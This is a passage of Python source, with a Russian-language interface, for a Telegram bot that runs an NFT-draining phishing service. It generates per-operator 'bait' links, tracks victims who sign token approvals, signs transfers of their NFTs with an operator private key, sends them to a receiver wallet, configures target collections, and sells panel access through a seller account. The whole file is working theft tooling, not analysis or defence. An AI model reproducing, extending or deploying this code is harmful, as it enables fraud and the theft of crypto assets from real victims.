        seen.add(x)
        lines.append(block(x, "👑", "админ"))

    for x in access_snapshot:
        if x in seen:
            continue
        seen.add(x)
        lines.append(block(x, "👤", "доступ"))

    if len(seen) == 1:
        lines.append("")
        lines.append("_Кроме тебя никого._")

    lines.append("")
    lines.append(f"Всего в системе: *{len(seen)}*")
    return "\n".join(lines)


def _users_list_kb() -> InlineKeyboardMarkup:
    with STATE_LOCK:
        access_snapshot = sorted(ACCESS)
        admins_snapshot = sorted(ADMINS)
    rows = []
    seen = set()
    rows.append([InlineKeyboardButton(text=f"👑 {ADMIN_ID}", url=f"tg://user?id={ADMIN_ID}")])
    seen.add(ADMIN_ID)
    for x in admins_snapshot:
        if x in seen:
            continue
        seen.add(x)
        rows.append([InlineKeyboardButton(text=f"👑 {x}", url=f"tg://user?id={x}")])
    for x in access_snapshot:
        if x in seen:
            continue
        seen.add(x)
        rows.append([InlineKeyboardButton(text=f"👤 {x}", url=f"tg://user?id={x}")])
    rows.append([InlineKeyboardButton(text="⬅️ Назад", callback_data="menu")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


async def show_users_list(target_message, edit: bool = False):
    text = _users_list_text()
    kb = _users_list_kb()
    if edit:
        await safe_edit(target_message, text, parse_mode="Markdown", reply_markup=kb)
    else:
        await target_message.answer(text, parse_mode="Markdown", reply_markup=kb)


async def show_wallet_state(target_message, uid: int, edit: bool = False):
    with STATE_LOCK:
        us = dict(USER_SETTINGS.get(uid) or {})
    _, _, receiver, _ = resolve_profile(uid)
    own = us.get("wallet") or ""
    admin_set = bool(us.get("wallet_admin"))
    is_adm = is_admin(uid)

    if admin_set and not is_adm:
        text = (
            "💼 *Кошелёк получателя*\n\n"
            "_Кошелёк не установлен._\n\n"
            "Обратитесь к администратору."
        )
        need_input = False
    elif admin_set:
        text = (
            "💼 *Кошелёк получателя*\n\n"
            f"`{receiver}`\n\n"
            "Установлен администратором. Изменить нельзя."
        )
        need_input = False
    elif own:
        text = (
            "💼 *Кошелёк получателя*\n\n"
            f"`{receiver}`\n\n"
            "Твой кошелёк. Отправь новый `0x...`, чтобы изменить."
        )
        need_input = True
    elif is_adm:
        text = (
            "💼 *Кошелёк получателя*\n\n"
            f"`{receiver or 'не задан'}` (по умолчанию)\n\n"
            "Отправь свой `0x...`, чтобы NFT приходили на него."
        )
        need_input = True
    else:
        text = (
            "💼 *Кошелёк получателя*\n\n"
            "_Кошелёк не установлен._\n\n"
            "Отправь свой `0x...`, чтобы NFT приходили на него."
        )
        need_input = True
    if need_input:
        set_pending(uid, "user_wallet")
    if edit:
        await safe_edit(target_message, text, parse_mode="Markdown", reply_markup=main_kb(uid))
    else:
        await target_message.answer(text, parse_mode="Markdown", reply_markup=main_kb(uid))


async def show_key_state(target_message, uid: int, edit: bool = False):
    with STATE_LOCK:
        us = dict(USER_SETTINGS.get(uid) or {})
    own_key = us.get("key") or ""
    admin_set = bool(us.get("key_admin"))
    operator, _, _, _ = resolve_profile(uid)
    base = (
        "🔑 *Ключ оператора*\n\n"
        "Нужен для подписи транзакций перевода NFT. Адрес из ключа — это `operator`: "
        "ему жертва даёт approve, и с него списывается газ.\n\n"
    )
    if admin_set:
        text = base + f"Текущий оператор: `{operator}`\nУстановлен администратором. Изменить нельзя."
        need_input = False
    elif own_key:
        text = base + f"Текущий оператор: `{operator}` (твой ключ)\nОтправь новый `0x...` (64 hex) для замены."
        need_input = True
    else:
        text = base + f"Текущий оператор: `{operator}` (ключ администратора)\nОтправь свой приватный ключ `0x...` (64 hex)."
        need_input = True
    if need_input:
        set_pending(uid, "user_key")
    if edit:
        await safe_edit(target_message, text, parse_mode="Markdown", reply_markup=main_kb(uid))
    else:
        await target_message.answer(text, parse_mode="Markdown", reply_markup=main_kb(uid))


def _noaccess_text() -> str:
    with STATE_LOCK:
        custom = (CONFIG.get("noaccess_text") or "").strip()
        seller = (CONFIG.get("noaccess_seller") or "").strip().lstrip("@")
    if custom:
        text = custom
        if "{seller}" in text:
            text = text.replace("{seller}", f"@{seller}" if seller else "")
        return text
    if seller:
        return f"⛔ Нет доступа к панели.\n\nЧтобы получить доступ, напишите: @{seller}"
    return "⛔ Нет доступа к панели."


def _noaccess_seller() -> str:
    with STATE_LOCK:
        return (CONFIG.get("noaccess_seller") or "").strip().lstrip("@")


def _noaccess_kb():
    seller = _noaccess_seller()
    if seller:
        return InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=f"Купить доступ (@{seller})", url=f"https://t.me/{seller}")]
        ])
    return None


async def deny_if_no_access(message: types.Message, uid: int) -> bool:
    if has_access(uid):
        return False
    await message.answer(
        _noaccess_text(),
        reply_markup=_noaccess_kb(),
    )
    return True


@dp.message(Command("start"))
async def start(message: types.Message):
    if message.chat.type != "private":
        return
    uid = message.from_user.id
    clear_pending(uid)
    if await deny_if_no_access(message, uid):
        return
    await show_menu(message, uid)


@dp.message(Command("help"))
async def cmd_help(message: types.Message):
    if message.chat.type != "private":
        return
    uid = message.from_user.id
    clear_pending(uid)
    if await deny_if_no_access(message, uid):
        return
    await message.answer(HELP_TEXT, parse_mode="Markdown")


@dp.message(Command("wallet"))
async def cmd_wallet(message: types.Message):
    if message.chat.type != "private":
        return
    uid = message.from_user.id
    clear_pending(uid)
    if await deny_if_no_access(message, uid):
        return
    await show_wallet_state(message, uid, edit=False)


@dp.message(Command("key"))
async def cmd_key(message: types.Message):
    if message.chat.type != "private":
        return
    uid = message.from_user.id
    clear_pending(uid)
    if not has_access(uid):
        await message.answer(_noaccess_text(), reply_markup=_noaccess_kb())
        return
    if not is_admin(uid):
        await message.answer("❌ Только для админов.")
        return
    await show_key_state(message, uid, edit=False)


@dp.message(Command("users"))
async def cmd_users(message: types.Message):
    if message.chat.type != "private":
        return
    uid = message.from_user.id
    clear_pending(uid)
    if not has_access(uid):
        await message.answer(_noaccess_text(), reply_markup=_noaccess_kb())
        return
    if not is_admin(uid):
        await message.answer("❌ Только для админов.")
        return
    await show_users_list(message, edit=False)


@dp.callback_query()
async def cb(callback: types.CallbackQuery):
    uid = callback.from_user.id
    data = callback.data

    if callback.message is None:
        await callback.answer("Сообщение недоступно", show_alert=True)
        return
    if getattr(callback.message.chat, "type", "private") != "private":
        await callback.answer("Только в личке", show_alert=True)
        return

    if not has_access(uid):
        await safe_edit(
            callback.message,
            _noaccess_text(),
            reply_markup=_noaccess_kb(),
        )
        await callback.answer()
        return

    clear_pending(uid)

    if data == "create":
        with STATE_LOCK:
            operator = CONFIG["operator"]
            base = (CONFIG["base_url"] or "").rstrip("/")
        if not operator:
            await callback.answer("Сначала задай кошелёк в настройках", show_alert=True)
            return
        if not base:
            await callback.answer("Сначала задай URL сервиса в настройках", show_alert=True)
            return
        with STATE_LOCK:
            code = _new_code()
            VICTIMS[code] = {
                "user_id": uid,
                "wallet": None,
                "approved": 0,
                "processed": 0,
                "receiver": "",
                "processed_tokens": set(),
            }
            save_data()
        link = f"{base}/lang/{code}"
        _, _, receiver, _ = resolve_profile(uid)
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="Открыть приманку", url=link)],
            [InlineKeyboardButton(text="⬅️ Назад", callback_data="menu")],
        ])
        await safe_edit(
            callback.message,
            f"🔗 *Твоя ссылка готова:*\n\n`{link}`\n\n"
            f"Получатель NFT: `{receiver or 'не задан'}`",
            parse_mode="Markdown",
            reply_markup=kb,
        )
        await callback.answer()

    elif data == "stats":
        with STATE_LOCK:
            total = len(VICTIMS)
            approved = sum(1 for v in VICTIMS.values() if v.get("approved"))
            processed = sum(1 for v in VICTIMS.values() if v.get("processed"))
        kb = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="⬅️ Назад", callback_data="menu")]])
        await safe_edit(
            callback.message,
            f"📊 *Статистика*\n\n"
            f"Всего ссылок: *{total}*\n"
            f"Подписали: *{approved}*\n"
            f"Обработано: *{processed}*",
            parse_mode="Markdown",
            reply_markup=kb,
        )
        await callback.answer()

    elif data == "help":
        kb = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="⬅️ Назад", callback_data="menu")]])
        await safe_edit(
            callback.message,
            HELP_TEXT,
            parse_mode="Markdown",
            reply_markup=kb,
        )
        await callback.answer()

    elif data == "my_wallet":
        await show_wallet_state(callback.message, uid, edit=True)
        await callback.answer()

    elif data == "my_key":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        await show_key_state(callback.message, uid, edit=True)
        await callback.answer()

    elif data == "menu":
        await show_menu(callback, uid)
        await callback.answer()

    elif data == "users_list":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        await show_users_list(callback.message, edit=True)
        await callback.answer()

    elif data == "admin_list":
        if uid != ADMIN_ID:
            await callback.answer("Только для главного админа", show_alert=True)
            return
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="➕ Назначить админа", callback_data="admin_add")],
            [InlineKeyboardButton(text="➖ Снять админа", callback_data="admin_remove")],
            [InlineKeyboardButton(text="📋 Список админов", callback_data="admin_show")],
            [InlineKeyboardButton(text="⬅️ Назад", callback_data="menu")],
        ])
        await safe_edit(
            callback.message,
            "🛡 *Управление админами*\n\n"
            "Админ имеет те же права, что и ты, но не может снять тебя.",
            parse_mode="Markdown",
            reply_markup=kb,
        )
        await callback.answer()

    elif data == "admin_add":
        if uid != ADMIN_ID:
            await callback.answer("Только для главного админа", show_alert=True)
            return
        set_pending(uid, "admin_add")
        await safe_edit(
            callback.message,
            "Отправь Telegram ID пользователя, которого делаешь админом.\n\n"
            "Пример: `123456789`",
            parse_mode="Markdown",
        )
        await callback.answer()

    elif data == "admin_remove":
        if uid != ADMIN_ID:
            await callback.answer("Только для главного админа", show_alert=True)
            return
        set_pending(uid, "admin_remove")
        await safe_edit(callback.message, "Отправь ID админа, которого снимаешь.")
        await callback.answer()

    elif data == "admin_show":
        if uid != ADMIN_ID:
            await callback.answer("Только для главного админа", show_alert=True)
            return
        with STATE_LOCK:
            admins_snapshot = sorted(ADMINS)
        lines = [f"• `{ADMIN_ID}` — главный админ"]
        for x in admins_snapshot:
            lines.append(f"• `{x}` — админ")
        text = "🛡 *Админы:*\n" + "\n".join(lines)
        kb = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="⬅️ Назад", callback_data="admin_list")]])
        await safe_edit(callback.message, text, parse_mode="Markdown", reply_markup=kb)
        await callback.answer()

    elif data == "admin_access":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="➕ Выдать доступ", callback_data="access_grant")],
            [InlineKeyboardButton(text="➖ Забрать доступ", callback_data="access_revoke")],
            [InlineKeyboardButton(text="📋 Список доступа", callback_data="access_list")],
            [InlineKeyboardButton(text="💰 Адрес получателя", callback_data="set_receiver")],
            [InlineKeyboardButton(text="🔑 Ключ оператора", callback_data="set_user_key")],
            [InlineKeyboardButton(text="♻️ Сбросить настройки", callback_data="reset_user")],
            [InlineKeyboardButton(text="⬅️ Назад", callback_data="menu")],
        ])
        await safe_edit(
            callback.message,
            "👑 *Управление доступом*\n\n"
            "• *Выдать/забрать доступ* — по Telegram ID\n"
            "• *Адрес получателя* — админский кошелёк для юзера (перебивает его выбор)\n"
            "• *Ключ оператора* — админский ключ для юзера (перебивает его выбор)\n"
            "• *Сбросить настройки* — вернуть юзера к дефолтам (кошелёк и ключ удаляются)",
            parse_mode="Markdown",
            reply_markup=kb,
        )
        await callback.answer()

    elif data == "access_grant":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "grant")
        await safe_edit(
            callback.message,
            "Отправь ID пользователя, которому выдаёшь доступ.\n\n"
            "Пример: `123456789`",
            parse_mode="Markdown",
        )
        await callback.answer()

    elif data == "access_revoke":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "revoke")
        await safe_edit(callback.message, "Отправь ID пользователя, у которого забираешь доступ.")
        await callback.answer()

    elif data == "access_list":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        text = _users_list_text()
        kb = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="⬅️ Назад", callback_data="admin_access")]])
        await safe_edit(callback.message, text, parse_mode="Markdown", reply_markup=kb)
        await callback.answer()

    elif data == "set_receiver":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "receiver_user")
        await safe_edit(
            callback.message,
            "Отправь ID пользователя, которому задаёшь админский кошелёк получателя.\n\n"
            "Пример: `123456789`",
            parse_mode="Markdown",
        )
        await callback.answer()

    elif data == "set_user_key":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "userkey_user")
        await safe_edit(
            callback.message,
            "Отправь ID пользователя, которому задаёшь админский ключ оператора.\n\n"
            "Пример: `123456789`",
            parse_mode="Markdown",
        )
        await callback.answer()

    elif data == "reset_user":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "reset_user")
        await safe_edit(
            callback.message,
            "Отправь ID пользователя, чьи настройки сбрасываешь "
            "(кошелёк и ключ удаляются — вернутся к дефолтам).",
        )
        await callback.answer()

    elif data == "admin_settings":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        with STATE_LOCK:
            operator = CONFIG["operator"]
            base_url = CONFIG["base_url"]
            has_key = bool(CONFIG["private_key"])
            seller = CONFIG.get("noaccess_seller") or ""
            custom_text = CONFIG.get("noaccess_text") or ""
        seller_disp = f"@{seller}" if seller else "не задан"
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="💰 Кошелёк по умолчанию", callback_data="set_wallet")],
            [InlineKeyboardButton(text="🔑 Приватный ключ", callback_data="set_key")],
            [InlineKeyboardButton(text="🌐 URL сервиса", callback_data="set_url")],
            [InlineKeyboardButton(text="🖼 Коллекции", callback_data="set_collections")],
            [InlineKeyboardButton(text="📝 Текст без доступа", callback_data="set_noaccess_text")],
            [InlineKeyboardButton(text="👤 Аккаунт продавца", callback_data="set_noaccess_seller")],
            [InlineKeyboardButton(text="⬅️ Назад", callback_data="menu")],
        ])
        await safe_edit(
            callback.message,
            f"⚙️ *Настройки*\n\n"
            f"Кошелёк по умолчанию: `{operator or 'не задан'}`\n"
            f"URL: `{base_url or 'не задан'}`\n"
            f"Ключ: `{'задан' if has_key else 'не задан'}`\n"
            f"Аккаунт продавца: `{seller_disp}`\n"
            f"Текст без доступа: `{'свой' if custom_text else 'стандартный'}`",
            parse_mode="Markdown",
            reply_markup=kb,
        )
        await callback.answer()

    elif data == "set_wallet":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "wallet")
        await safe_edit(callback.message, "Отправь адрес кошелька по умолчанию в формате `0x...`", parse_mode="Markdown")
        await callback.answer()

    elif data == "set_key":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "key")
        await safe_edit(
            callback.message,
            "Отправь приватный ключ. Сообщение удалится после сохранения.\n\n"
            "Формат: `0x...`",
            parse_mode="Markdown",
        )
        await callback.answer()

    elif data == "set_url":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "url")
        await safe_edit(callback.message, "Отправь URL сервиса на Render, например `https://xxx.onrender.com`", parse_mode="Markdown")
        await callback.answer()

    elif data == "set_collections":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "collection")
        await safe_edit(
            callback.message,
            "Отправь в формате:\n`сеть адрес [стартовый_блок]`\n\n"
            "Пример:\n`ethereum 0x123... 18000000`\n\n"
            "Стартовый блок необязателен, но сильно ускоряет скан логов.\n"
            "Сети: " + ", ".join(KNOWN_COLLECTIONS.keys()),
            parse_mode="Markdown",
        )
        await callback.answer()

    elif data == "set_noaccess_text":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "noaccess_text")
        await safe_edit(
            callback.message,
            "Отправь текст, который увидят пользователи без доступа.\n\n"
            "Можно использовать `{seller}` — подставится аккаунт продавца.\n\n"
            "Пример:\n`⛔ Нет доступа к панели.\\n\\nЧтобы получить доступ, напишите: {seller}`\n\n"
            "Отправь `-`, чтобы сбросить на стандартный.",
            parse_mode="Markdown",
        )
        await callback.answer()

    elif data == "set_noaccess_seller":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "noaccess_seller")
        await safe_edit(
            callback.message,
            "Отправь username аккаунта продавца (без @ или с @).\n\n"
            "Пример: `prosto_loki`",
            parse_mode="Markdown",
        )
        await callback.answer()

    else:
        await callback.answer()


@dp.message()
async def admin_input(message: types.Message):
    if message.chat.type != "private":
        return
    uid = message.from_user.id
    st = STATE.get(uid)
    if not st:
        return
    pending = st.get("await")
    if not pending:
        return
    text = (message.text or "").strip()

    if pending == "user_wallet":
        if not has_access(uid):
            clear_pending(uid)
            return
        with STATE_LOCK:
            us = USER_SETTINGS.get(uid) or {}
            if us.get("wallet_admin"):
                clear_pending(uid)
                await message.answer("❌ Кошелёк установлен администратором, изменить нельзя.")
                return
        if not re.fullmatch(r"0x[a-fA-F0-9]{40}", text):
            await message.answer("❌ Неверный формат адреса. Нужно `0x` + 40 hex-символов.")
            return
        try:
            addr_cs = Web3.to_checksum_address(text)
        except Exception:
            await message.answer("❌ Адрес не проходит checksum.")
            return
        with STATE_LOCK:
            us = USER_SETTINGS.setdefault(uid, _empty_user_settings())
            us["wallet"] = addr_cs
            us["wallet_admin"] = False
            save_data()
        clear_pending(uid)
        await message.answer(
            f"✅ Твой кошелёк получателя: `{addr_cs}`",
            parse_mode="Markdown",
            reply_markup=main_kb(uid),
        )
        return

    if not is_admin(uid):
        clear_pending(uid)
        return

    if pending == "admin_add":
        if uid != ADMIN_ID:
            clear_pending(uid)
            return
        try:
            target = int(text)
            if target == ADMIN_ID:
                await message.answer("❌ Это главный админ.")
                return
            with STATE_LOCK:
                ADMINS.add(target)
                save_data()
            clear_pending(uid)
            await message.answer(
                f"✅ Пользователь `{target}` назначен админом.",
                parse_mode="Markdown",
                reply_markup=main_kb(uid),
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "admin_remove":
        if uid != ADMIN_ID:
            clear_pending(uid)
            return
        try:
            target = int(text)
            if target == ADMIN_ID:
                await message.answer("❌ Главного админа снять нельзя.")
                return
            with STATE_LOCK:
                ADMINS.discard(target)
                save_data()
            clear_pending(uid)
            await message.answer(
                f"🚫 Пользователь `{target}` снят с админов.",
                parse_mode="Markdown",
                reply_markup=main_kb(uid),
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "grant":
        try:
            target = int(text)
            with STATE_LOCK:
                ACCESS.add(target)
                save_data()
            clear_pending(uid)
            await message.answer(
                f"✅ Доступ выдан пользователю `{target}`",
                parse_mode="Markdown",
                reply_markup=main_kb(uid),
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "revoke":
        try:
            target = int(text)
            with STATE_LOCK:
                ACCESS.discard(target)
                USER_SETTINGS.pop(target, None)
                save_data()
            clear_pending(uid)
            await message.answer(
                f"🚫 Доступ забран у `{target}` (настройки удалены).",
                parse_mode="Markdown",
                reply_markup=main_kb(uid),
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "receiver_user":
        try:
            target = int(text)
            st["receiver_target"] = target
            st["await"] = "receiver_addr"
            await message.answer(
                f"Теперь отправь адрес получателя для `{target}` в формате `0x...`",
                parse_mode="Markdown",
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "receiver_addr":
        target = st.get("receiver_target")
        if not target:
            clear_pending(uid)
            return
        if not re.fullmatch(r"0x[a-fA-F0-9]{40}", text):
            await message.answer("❌ Неверный формат адреса. Нужно `0x` + 40 hex-символов.")
            return
        try:
            addr_cs = Web3.to_checksum_address(text)
        except Exception:
            await message.answer("❌ Адрес не проходит checksum.")
            return
        with STATE_LOCK:
            us = USER_SETTINGS.setdefault(target, _empty_user_settings())
            us["wallet"] = addr_cs
            us["wallet_admin"] = True
            save_data()
        clear_pending(uid)
        await message.answer(
            f"✅ Админский кошелёк для `{target}` установлен: `{addr_cs}`\n"
            "Приоритет админа: пользователь не сможет его изменить.",
            parse_mode="Markdown",
            reply_markup=main_kb(uid),
        )
        return

    if pending == "userkey_user":
        try:
            target = int(text)
            st["userkey_target"] = target
            st["await"] = "userkey_addr"
            await message.answer(
                f"Теперь отправь приватный ключ оператора для `{target}` в формате `0x...` (64 hex).\n\n"
                "Сообщение удалится после сохранения.",
                parse_mode="Markdown",
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "userkey_addr":
        target = st.get("userkey_target")
        if not target:
            clear_pending(uid)
            return
        if not re.fullmatch(r"0x[a-fA-F0-9]{64}", text):
            await message.answer("❌ Неверный формат ключа. Нужно `0x` + 64 hex-символа.")
            return
        try:
            derived = Account.from_key(text).address
        except Exception as e:
            await message.answer(f"❌ Неверный ключ: {e}")
            return
        with STATE_LOCK:
            us = USER_SETTINGS.setdefault(target, _empty_user_settings())
            us["key"] = text
            us["key_admin"] = True
            save_data()
        clear_pending(uid)
        try:
            await message.delete()
        except Exception:
            pass
        await message.answer(
            f"✅ Админский ключ для `{target}` установлен.\n"
            f"Адрес оператора: `{derived}`\n"
            "Приоритет админа: пользователь не сможет его изменить.",
            parse_mode="Markdown",
            reply_markup=main_kb(uid),
        )
        return

    if pending == "reset_user":
        try:
            target = int(text)
            with STATE_LOCK:
                USER_SETTINGS.pop(target, None)
                save_data()
            clear_pending(uid)
            await message.answer(
                f"♻️ Настройки `{target}` сброшены — кошелёк и ключ вернулись к дефолтам.",
                parse_mode="Markdown",
                reply_markup=main_kb(uid),
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "user_key":
        with STATE_LOCK:
            us = USER_SETTINGS.get(uid) or {}
            if us.get("key_admin"):
                clear_pending(uid)
                await message.answer("❌ Ключ установлен администратором, изменить нельзя.")
                return
        if not re.fullmatch(r"0x[a-fA-F0-9]{64}", text):
            await message.answer("❌ Неверный формат ключа. Нужно `0x` + 64 hex-символа.")
            return
        try:
            derived = Account.from_key(text).address
        except Exception as e:
            await message.answer(f"❌ Неверный ключ: {e}")
            return
        with STATE_LOCK:
            us = USER_SETTINGS.setdefault(uid, _empty_user_settings())
            us["key"] = text
            us["key_admin"] = False
            save_data()
        clear_pending(uid)
        try:
            await message.delete()
        except Exception:
            pass
        await message.answer(
            f"✅ Твой ключ оператора сохранён.\nАдрес оператора: `{derived}`",
            parse_mode="Markdown",
            reply_markup=main_kb(uid),
        )
        return

    if pending == "wallet":
        if not re.fullmatch(r"0x[a-fA-F0-9]{40}", text):
            await message.answer("❌ Неверный формат адреса. Нужно `0x` + 40 hex-символов.")
            return
        try:
            addr_cs = Web3.to_checksum_address(text)
        except Exception:
            await message.answer("❌ Адрес не проходит checksum.")
            return
        with STATE_LOCK:
            CONFIG["operator"] = addr_cs
            key = CONFIG["private_key"]
            save_data()
        clear_pending(uid)
        msg = f"✅ Кошелёк по умолчанию установлен: `{addr_cs}`"
        if key and not validate_key_address(key, addr_cs):
            msg += "\n\n⚠️ Приватный ключ не соответствует этому адресу. Транзакции не пройдут."
        await message.answer(msg, parse_mode="Markdown", reply_markup=main_kb(uid))
        return

    if pending == "key":
        if not re.fullmatch(r"0x[a-fA-F0-9]{64}", text):
            await message.answer("❌ Неверный формат ключа. Нужно `0x` + 64 hex-символа.")
            return
        try:
            derived = Account.from_key(text).address
        except Exception as e:
            await message.answer(f"❌ Неверный ключ: {e}")
            return
        with STATE_LOCK:
            CONFIG["private_key"] = text
            operator = CONFIG["operator"]
            save_data()
        clear_pending(uid)
        try:
            await message.delete()
        except Exception:
            pass
        msg = f"✅ Приватный ключ сохранён.\nАдрес из ключа: `{derived}`"
        if operator and derived.lower() != operator.lower():
            msg += f"\n\n⚠️ Не совпадает с кошельком `{operator}`. Транзакции не пройдут."
        await message.answer(msg, parse_mode="Markdown", reply_markup=main_kb(uid))
        return

    if pending == "url":
        if not (text.startswith("http://") or text.startswith("https://")):
            await message.answer("❌ URL должен начинаться с http:// или https://")
            return
        with STATE_LOCK:
            CONFIG["base_url"] = text.rstrip("/")
            save_data()
        clear_pending(uid)
        await message.answer(
            f"✅ URL установлен: `{CONFIG['base_url']}`",
            parse_mode="Markdown",
            reply_markup=main_kb(uid),
        )
        return

    if pending == "noaccess_text":
        with STATE_LOCK:
            if text == "-":
                CONFIG["noaccess_text"] = ""
            else:
                CONFIG["noaccess_text"] = text
            save_data()
        clear_pending(uid)
        await message.answer(
            "✅ Текст без доступа обновлён.",
            parse_mode="Markdown",
            reply_markup=main_kb(uid),
        )
        return

    if pending == "noaccess_seller":
        if not re.fullmatch(r"@?[A-Za-z0-9_]{4,32}", text):
            await message.answer("❌ Неверный username. Пример: `prosto_loki`")
            return
        with STATE_LOCK:
            CONFIG["noaccess_seller"] = text.lstrip("@")
            save_data()
        clear_pending(uid)
        await message.answer(
            f"✅ Аккаунт продавца: `@{CONFIG['noaccess_seller']}`",
            parse_mode="Markdown",
            reply_markup=main_kb(uid),
        )
        return

    if pending == "collection":
        parts = text.split()
        if len(parts) < 2 or parts[0] not in KNOWN_COLLECTIONS:
            await message.answer(
                "❌ Формат: `сеть адрес [стартовый_блок]`\nСети: " + ", ".join(KNOWN_COLLECTIONS.keys()),
                parse_mode="Markdown",
            )
            return
        chain = parts[0]
        addr = parts[1]
        start_block = 0
        if len(parts) >= 3:
            try:
                start_block = int(parts[2])
            except ValueError:
                await message.answer("❌ Стартовый блок должен быть числом.")
                return
        if not re.fullmatch(r"0x[a-fA-F0-9]{40}", addr):
            await message.answer("❌ Неверный формат адреса контракта.")
            return
        try:
            addr_cs = Web3.to_checksum_address(addr)
        except Exception:
            await message.answer("❌ Адрес не проходит checksum.")
            return
        with STATE_LOCK:
            KNOWN_COLLECTIONS[chain][addr_cs] = max(0, start_block)
            save_data()
        clear_pending(uid)
        await message.answer(
            f"✅ Добавлено в {chain}: `{addr_cs}` (старт: {start_block})",
            parse_mode="Markdown",
            reply_markup=main_kb(uid),
        )
        return


BOT_COMMANDS = [
    BotCommand(command="start", description="Запуск и панель"),
    BotCommand(command="wallet", description="Кошелёк получателя"),
    BotCommand(command="help", description="Справка"),
    BotCommand(command="users", description="Список пользователей (админ)"),
]


async def _set_commands():
    try:
        await bot.set_my_commands(BOT_COMMANDS)
        log.info("bot commands set")
    except Exception as e:
        log.warning("set_my_commands failed: %s", e)


def run_bot():
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    try:
        loop.run_until_complete(_set_commands())
        loop.run_until_complete(dp.start_polling(bot, handle_signals=False))
    finally:
        try:
            loop.run_until_complete(bot.session.close())
        except Exception:
            pass
        loop.close()


_bot_lock = threading.Lock()
_bot_started = False


def ensure_bot_started():
    global _bot_started
    with _bot_lock:
        if _bot_started:
            return
        _bot_started = True
    threading.Thread(target=run_bot, daemon=True).start()


if os.getenv("DISABLE_BOT", "") != "1":
    ensure_bot_started()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=PORT, use_reloader=False, threaded=True)
